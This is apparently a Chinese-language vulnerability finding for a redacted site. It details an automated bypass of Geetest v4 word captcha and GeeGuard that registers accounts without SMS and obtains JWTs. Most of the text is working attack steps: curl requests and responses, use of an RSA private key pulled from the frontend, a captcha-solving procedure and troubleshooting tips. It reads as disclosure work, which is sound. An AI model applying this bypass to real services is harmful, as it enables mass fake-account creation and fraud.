# 极验 v4 word + GeeGuard 双层人机校验全自动绕过，零短信注册并取得有效 JWT
# 实测环境：Linux + xvfb-run + node/playwright(chromium headless)，出口代理 127.0.0.1:17890
# 零凭据、零 Cookie、零人工交互、零短信

# ============ 0) 三层判据先立起来（同一浏览器会话内顺序执行）============
# REQ#1 不带任何验证码参数 → 200 {"code":20003,"data":"<RSA密文>","succeed":false}
#     ⇒ 第 1 层门 = 极验，data 是 captcha_id 的 RSA 密文
# REQ#2 补极验参数 → 200 {"code":20006,"data":"<RSA密文>","succeed":false}
#     ⇒ 极验已过，换发第 2 层门 = GeeGuard，data 是 appId 的 RSA 密文
# REQ#3 补 geeToken → 200 {"code":0,"message":"Success","data":{"accessToken":...,"refreshToken":...}}
#     ⇒ 双层全过 + 无 phone/smsCode 仍注册成功并签发 JWT

curl -sk --noproxy '*' -X POST 'https://<target>/api/auth/v3/signUp' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=<rand8>&password=<Ip公钥RSA密文>&currency=USDT&language=zh-CN&registerMode=un&popularizeMessage=<站点register页URL>%20null'
# → {"code":20003,"data":"aU5UBHdj/GVq4bcz...","succeed":false}

# ============ 1) 两层门的参数都能离线自解（证明不需要真人）============
# 前端 bundle（vendor-*.js）里内嵌 2048bit RSA 私钥 vh；PKCS1v15 解 data：
#   20003 的 data → b'651aa0afdce5a83090a1c9385b9deb95'      # 极验 captcha_id
#   20006 的 data → b'uitdugvv2hosdvmavntmqtkqfza8tgnc'      # GeeGuard appId
# 只要前端还内嵌私钥，就是纯静态可解，与目标是否在线无关

# ============ 2) 第 1 层：极验 v4 word 点选，浏览器内脚本求解 ============
# 关键点（每轮都要断言，不通过就别提交）：
#   · 加载极验 v4 word 组件到 div.geetest_bg（bg 图 300x200）
#   · await img.decode() 成功，w=300 h=200（图没加载就不能点，否则坐标全错）
#   · OCR 取提示字（3 个字），按校准映射决定点击位置（左/中/右 三槽需用历史样本校准一次）
#     💡 提示字的离线反查可参考 kb#748（提示字图片文件名 = md5(汉字UTF-8)，
#        CJK 0x4E00-0x9FFF 全枚举建表即可零误差解出 3 个提示字）
#   · 逐字点击 div.geetest_bg_*，每次点击后校验 document.elementFromPoint(x,y)
#     命中 DIV.geetest_bg_*（不命中说明定位到了浮层/遮罩，必须重算）
#   · 点“确定”，校验 submit 按钮类名已去掉 geetest_disable、mark 非空
#   · 抓 verify 响应：期望 {"result":"success","fail_count":0,
#        "seccode":{"pass_token":"...","gen_time":"<10位>","captcha_output":"..."}}
#   实测两轮均 success / fail_count=0

# ============ 3) 第 2 层：GeeGuard，无人工交互产出 gee_token ============
# 用第 1 步解出的 appId 在页面内初始化：
#     window.initGeeGuard({appId: '<appId>'}, d => {
#         d.status === 'success' && d.data.gee_token ? resolve(d.data.gee_token) : reject(d)
#     })
# SDK 自行加载并跑完行为验证，回调里直接拿到 gee_token（形如 R0VFAAMp4qOqW8vzU1yrmKwTbCf_...）
# 服务端侧可见一次 POST https://riskct.geetest.com/g2/api/v1/client_report/<appId>（风控上报，不影响放行）

# ============ 4) 最后一发：补 geeToken，注册成功并被直接签发 JWT ============
curl -sk --noproxy '*' -X POST 'https://<target>/api/auth/v3/signUp' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=<rand8>&password=<Ip公钥RSA密文>&currency=USDT&language=zh-CN&registerMode=un&popularizeMessage=<站点register页URL>%20null&geeToken=<上一步的gee_token>'
# → 200 {"code":0,"traceId":null,"message":"Success",
#        "data":{"accessToken":"eyJhbGciOiJIUzUxMiJ9...","refreshToken":"eyJ...",
#                "tokenExpireIn":<ms>,"useInfo":{...}}}
# JWT payload 关键字段：{"authenticated":true,"sub":"<username>","brandId":100,"exp":...}

# ============ 判据 ============
# 成立（缺一不可）：
#   a. 无验证码参数恒 20003；只有极验参数恒 20006；补 geeToken 才 code:0
#   b. 最终成功的请求体里 **没有** phone / dialCode / smsCode / isCheckSmsCode
#      （前两发带的 isCheckSmsCode=1/unofficial=1 在 geeToken 重试分支被丢弃）
#   c. 响应直接下发 accessToken，payload 含 authenticated:true
# 证伪：若不带 geeToken 也能 code:0，或不带短信码会被要求补 smsCode，则本结论不成立

# ============ 失败常见原因 ============
# · 一直 20003 重发：captcha_id 与 pass_token 不配对，或 lot_number/gen_time 过期（gen_time 是 10 位秒）
# · 极验 success 但服务端仍 20003：pass_token/captcha_output 有一个字段没带上或复制时被截断
# · 一直 20006：GeeGuard 回调没等到 status==='success'（必须等回调，别抢跑），或页面不同源导致 SDK 拒绝初始化
# · 密码报「不能为空」：口令必须用前端 Ip 公钥 RSA(PKCS1v15) 加密，明文直接被拒
# · 坐标全错：图没 decode 就点，或用 RGB 模板匹配（这版是 word 点选，要 OCR + 位置映射校准）
# · 前置环境：必须用能跑 headless Chromium 的 node+playwright（xvfb-run）；纯 requests 无法过 GeeGuard

# ============ 关联机制（前端源码原文，vendor-3-*.js）============
# const Py=20003, Ry=20006;
# if (o == Ry) { const c = await Td(s);
#   window.initGeeGuard({appId: c}, d => {
#     d.status === "success" && d.data.gee_token ? u(d.data.gee_token) : ... })
# }
# 重试分支里 p.geeToken = w   ⇒ 20006 即 GeeGuard 门，字段名就是 geeToken

# ============ 影响边界 ============
# 零凭据 + 无人工 + 无短信即可拿到带 authenticated:true 的有效 JWT，
# 注册侧防刷体系（极验 word + GeeGuard + isCheckSmsCode）整体失效，
# 可用于批量造号并直接进入下单/充值/活动链路。
# 本轮未完成这些账号的资金操作，故定 high，不主张 critical。